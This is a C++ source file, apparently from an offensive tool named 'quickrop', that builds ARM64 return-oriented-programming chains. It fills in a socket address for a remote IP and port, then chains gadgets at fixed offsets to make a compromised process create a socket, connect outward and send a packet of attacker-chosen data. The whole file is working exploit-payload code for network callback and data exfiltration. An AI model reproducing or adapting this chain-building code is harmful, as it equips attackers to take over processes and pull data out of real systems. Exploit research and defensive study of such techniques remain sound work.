#include "rop_udp.hpp"

namespace quickrop::rop {

std::array<uint8_t, 16> sockaddr(SocketAddress address) {
    std::array<uint8_t, 16> result{};
    result[0] = 16;
    result[1] = 2;
    result[2] = static_cast<uint8_t>(address.port >> 8);
    result[3] = static_cast<uint8_t>(address.port);
    for (size_t i = 0; i < address.ip.size(); ++i) result[i + 4] = address.ip[i];
    return result;
}

bool mov_w0_2_x19(Stack& stack, uint64_t x19, uint64_t next_rva) {
    return stack.mov_w0_2(stack.api(next_rva), x19);
}

bool connect(Stack& stack, SocketAddress remote, uint64_t fd_scratch) {
    if (fd_scratch < 0x30) return false;
    const auto address = sockaddr(remote);
    return stack.x8(stack.api(rva::SOCKET), stack.api(rva::ZERO_X0), 2, 0, 0) &&
           stack.zero_x0(stack.api(rva::MOV_X2_X0)) &&
           stack.mov_x2_x0(stack.api(rva::MOV_W0_2)) &&
           stack.mov_w0_2(stack.api(rva::MOV_X1_X0), 0) &&
           stack.mov_x1_x0(stack.api(rva::PURE_BLR), 0, 0) &&
           stack.pure_blr(stack.api(rva::WRITER), 0, fd_scratch - 0x30) &&
           stack.writer(stack.api(rva::MOV_W0_2), 0, 0, 0, 0) &&
           mov_w0_2_x19(stack, 16, rva::X8_LOAD) &&
           stack.x8(stack.api(rva::CONNECT), stack.api(rva::MOV_X2_X0), 0, 0, 0) &&
           stack.mov_x2_x0(stack.api(rva::DATA_GADGET)) &&
           stack.data(address, stack.api(rva::MOV_X1_X0), {}) &&
           stack.mov_x1_x0(stack.api(rva::LOAD_HANDLE), 0, fd_scratch - 0x28) &&
           stack.load_handle(stack.api(rva::PURE_BLR), fd_scratch - 0x28) &&
           stack.pure_blr(stack.api(rva::MOV_W0_2), 0, 0);
}

bool header_word(Stack& stack, uint64_t packet, size_t index, uint64_t word, uint64_t next) {
    if (index >= 4 || packet < 0x30) return false;
    return mov_w0_2_x19(stack, word, rva::X8_LOAD) &&
           stack.x8(0, stack.api(rva::WRITER), 0, 0, packet + 8 * index - 0x30) &&
           stack.writer(next, 0, 0, 0, 0);
}

bool send_scratch(Stack& stack, uint64_t fd_scratch, uint64_t packet, uint64_t length,
                  uint64_t next, uint64_t restore_x19, uint64_t restore_x20) {
    if (fd_scratch < 0x30) return false;
    return mov_w0_2_x19(stack, length, rva::X8_LOAD) &&
           stack.x8(stack.api(rva::SEND), stack.api(rva::MOV_X2_X0), packet, 0, 0) &&
           stack.mov_x2_x0(stack.api(rva::MOV_X1_X20)) &&
           stack.mov_x1_x20(stack.api(rva::LOAD_HANDLE),
                            {0, 0, 0, 0, 0, fd_scratch - 0x28, 0}) &&
           stack.load_handle(stack.api(rva::CALL_X3X4), fd_scratch - 0x28) &&
           stack.call_x3x4(next, restore_x19, restore_x20);
}

}
